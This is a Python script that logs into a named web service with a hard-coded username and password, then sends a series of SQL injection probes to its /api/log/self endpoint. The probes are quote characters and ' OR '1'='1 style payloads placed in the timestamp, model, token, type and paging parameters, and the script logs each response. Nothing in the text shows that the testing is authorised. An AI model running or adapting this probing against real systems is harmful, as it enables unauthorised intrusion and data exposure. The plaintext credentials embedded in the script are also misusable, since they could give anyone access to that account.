#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, urllib.parse, datetime
OUT = "se245688_out.txt"; L = []
def log(*a):
    s = " ".join(str(x) for x in a); L.append(s); print(s, flush=True)
    try: open(OUT, "w").write("\n".join(L) + "\n")
    except Exception: pass
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
def call(method, url, body=None, headers=None, timeout=20):
    data = json.dumps(body).encode() if body is not None else None
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*"}
    if headers: h.update(headers)
    if data: h["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0
def row(tag, st, body, dt):
    b = body.replace("\n", " ")[:260]
    log(f"[{tag}] -> {st} ({dt:.2f}s) len={len(body)} {b!r}")
def main():
    log("SE245688R2 START", datetime.datetime.utcnow().isoformat())
    B = "https://key.mux.la"
    st, body, dt = call("POST", B + "/api/user/login", {"username": "mike_wilson", "password": "Rk9mT4xWq2Zp7b"})
    tok = json.loads(body)["data"]["access_token"]
    H = {"Authorization": "Bearer " + tok, "New-Api-User": "284"}
    S, E = "1798700000", "1798900000"
    probes = [
      ("logself_ts", f"/api/log/self?p=0&page_size=10&start_timestamp={S}&end_timestamp={E}"),
      ("logself_ts_t1", f"/api/log/self?p=0&page_size=10&type=1&start_timestamp={S}&end_timestamp={E}"),
      ("logself_s_q", f"/api/log/self?p=0&page_size=10&start_timestamp={S}%27&end_timestamp={E}"),
      ("logself_e_q", f"/api/log/self?p=0&page_size=10&start_timestamp={S}&end_timestamp={E}%27"),
      ("logself_s_bool", f"/api/log/self?p=0&page_size=10&start_timestamp={S}%20OR%201=1&end_timestamp={E}"),
      ("logself_e_bool", f"/api/log/self?p=0&page_size=10&start_timestamp={S}&end_timestamp={E}%20OR%201=1"),
      ("logself_model_q", f"/api/log/self?p=0&page_size=10&start_timestamp={S}&end_timestamp={E}&model_name=" + urllib.parse.quote("grok'")),
      ("logself_model_or", f"/api/log/self?p=0&page_size=10&start_timestamp={S}&end_timestamp={E}&model_name=" + urllib.parse.quote("' OR '1'='1")),
      ("logself_token_q", f"/api/log/self?p=0&page_size=10&start_timestamp={S}&end_timestamp={E}&token_name=" + urllib.parse.quote("k'")),
      ("logself_type_q", f"/api/log/self?p=0&page_size=10&start_timestamp={S}&end_timestamp={E}&type=1%27"),
      ("logself_p_q", f"/api/log/self?p=0%27&page_size=10&start_timestamp={S}&end_timestamp={E}"),
      ("logself_ps_q", f"/api/log/self?p=0&page_size=10%27&start_timestamp={S}&end_timestamp={E}"),
    ]
    for tag, p in probes:
        st, body, dt = call("GET", B + p, headers=H); row(tag, st, body, dt); time.sleep(0.4)
    log("SE245688R2 DONE", datetime.datetime.utcnow().isoformat())
if __name__ == "__main__":
    try: main()
    except Exception as ex: log("FATAL", repr(ex))
